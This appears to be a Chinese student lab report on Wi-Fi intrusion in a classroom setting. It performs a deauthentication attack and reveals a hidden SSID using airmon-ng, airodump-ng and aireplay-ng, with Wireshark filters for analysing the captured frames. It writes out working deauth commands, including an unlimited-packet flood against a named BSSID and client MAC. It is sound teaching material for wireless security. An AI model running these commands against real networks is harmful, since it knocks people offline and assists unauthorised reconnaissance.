# 第三章：无线接入网入侵与防御

## 实验一：基于 aireplay-ng 的 Deauthentication 攻击

### 步骤一：完成攻击

1. 配置指定⽹卡 wlan0 进⼊监听模式

sudo airmon-ng start wlan0

1. 开始以channel hopping模式抓包，获取⽬标 WiFi 的 BSSID 和信道。

sudo airodump-ng wlan0mon

![1775109558099](image/README/1775109558099.png)

- **目标 WiFi 的 BSSID** ：`82:1C:6D:AA:EC:BF`
- **目标 WiFi 的信道** ：`1`
- **目标 WiFi 的 ESSID (网络名称)** ：`HUAWEI-Mobile`

1. 设置⽆线⽹卡监听的信道与⽬标 WiFi ⼀致

sudo airmon-ng start wlan0mon 1

![1775109741312](image/README/1775109741312.png)
1. 使⽤ aireplay-ng 完成 Deauthentication 攻击。

\--deauth 0 表示发送⽆限数量的解除验证数据包

```
sudo aireplay-ng --deauth 0 -a 82:1C:6D:AA:EC:BF -c AA:BB:CC:DD:EE:FF wlan0mon
```
![1775110367011](image/README/1775110367011.png)
-a 设置⽬标 WIFI 的 BSSID

-c 设置你准备攻击的设备的 BSSID，例如你⾃⼰的⼿机的 MAC 地址。

注意，当不添加 -c 参数时，默认会⼴播解除验证数据包，使得任意设备均⽆法

连接成功⽬标 WiFi。但在实验环境中尽量不要这样做，会影响到其他同学的实验结果。

aireplay-ng --deauth 0 -a \[ROUTER\_BSSID] -c

\[TARGET\_MAC\_ADDRESS] wlan0mon

### 步骤二：捕获并分析攻击流量

1. 打开两个终端。在其中⼀个终端上使⽤ airodump-ng 指定信道开启抓包，

并存储捕获到的流量包。

sudo airodump-ng wlan0mon --channel 1 -w saved --beacons
![1775110703320](image/README/1775110703320.png)
1. 当抓包开启后，在另⼀个终端上，使⽤ aireplay-ng 进⾏

Deauthentication 攻击。

aireplay-ng --deauth 10 -a \[ROUTER\_BSSID] -c

\[TARGET\_MAC\_ADDRESS] wlan0mon
![1775110676873](image/README/1775110676873.png)
1. 停⽌抓包。
2. 使⽤ Wireshark 打开捕获到的流量包，找到 Deauthentication 报

![1775110819151](image/README/1775110819151.png)

## 思考题一
### 1. 在分析数据包的过程中，如何快速过滤出所有的 Deauthentication 数据包？
请给出对应的 Wireshark 过滤语法及截图。
在 Wireshark 顶部的过滤栏输入以下命令，即可快速定位 Deauthentication 报文：
```wlan.fc.type_subtype == 0x0c```
![1775110725395](image/README/1775110725395.png)
### 2. 请分析你捕获到的数据包，找出其中 ROUTER_BSSID 和
TARGET_MAC_ADDRESS 均为你自己设备的数据包。请给出对应的
Wireshark 过滤语法及截图。
在 Wireshark 顶部的过滤栏输入以下命令，即可快速定位 Deauthentication 报文：
```wlan.fc.type_subtype == 0x0c && wlan.bssid == 82:1C:6D:AA:EC:BF && wlan.da == AA:BB:CC:DD:EE:FF```
![1775111167497](image/README/1775111167497.png)
### 3. 请分析你捕获到的数据包，Deauthentication 数据包是何种 802.11 类型的
帧，例如是管理帧、控制帧还是数据帧，通过报文中的哪个字段可以判断
其类型？
![1775111242604](image/README/1775111242604.png)
## 实验二：发现隐藏 SSID

隐藏 SSID：HUAWEI-Mobile2

密码：12345678

1. 配置指定⽹卡 wlan0 进⼊监听模式

sudo airmon-ng start wlan0

1. 开始以channel hopping模式抓包，发现隐藏 SSID 的 BSSID 和信道。

sudo airodump-ng wlan0mon
![1775111576296](image/README/1775111576296.png)

62:81:48:B1:EC:BF正是隐藏的 HUAWEI-Mobile2（信号强度 -26，信道 12）

1. ⽤ airodump-ng 指定信道开启抓包，并存储捕获到的流量包。查看隐藏

SSID 当前 ESSID 名称。

sudo airodump-ng wlan0mon --channel 12 -w saved --beacons

1. ⽤ aireplay-ng 向指定 AP 发送 1 个解除认证⼴播包

sudo aireplay-ng --deauth 1 -a 62:81:48:B1:EC:BF wlan0mon --

ignore-negative-one
![1775111715294](image/README/1775111715294.png)
1. 等待客户端重连，并观察 airodump-ng 的输出信息变化，可以看到原先

BSSID 62:81:48:B1:EC:BF 对应 AP 在 airodump-ng 的控制台中 ESSID 字段变化为

HUAWEI-Mobile2，这就是刚才隐藏的⽬标⽹络 SSID 被我们“发现”了。

## 思考题二
### 1. 分析捕获到的数据包，查找目标隐藏 SSID 62:81:48:B1:EC:BF 发出的所
有 Beacon 报文，并查看报文中 SSID 字段设置。请给出对应的 Wireshark
过滤语法。
Wireshark 过滤语法：
wlan.bssid == 62:81:48:B1:EC:BF && wlan.fc.type_subtype == 0x08
![1775112352174](image/README/1775112352174.png)
### 2. 分析捕获到的数据包，查找哪些报文中包含了隐藏 SSID
62:81:48:B1:EC:BF 的 ESSID 名称？请给出任意一条报文的编号、报文的
802.11 协议帧类型。请给出对应的 Wireshark 过滤语法。
Wireshark 过滤语法：
wlan.bssid == 62:81:48:B1:EC:BF && wlan.ssid contains "HUAWEI-Mobile2"
![1775112374430](image/README/1775112374430.png)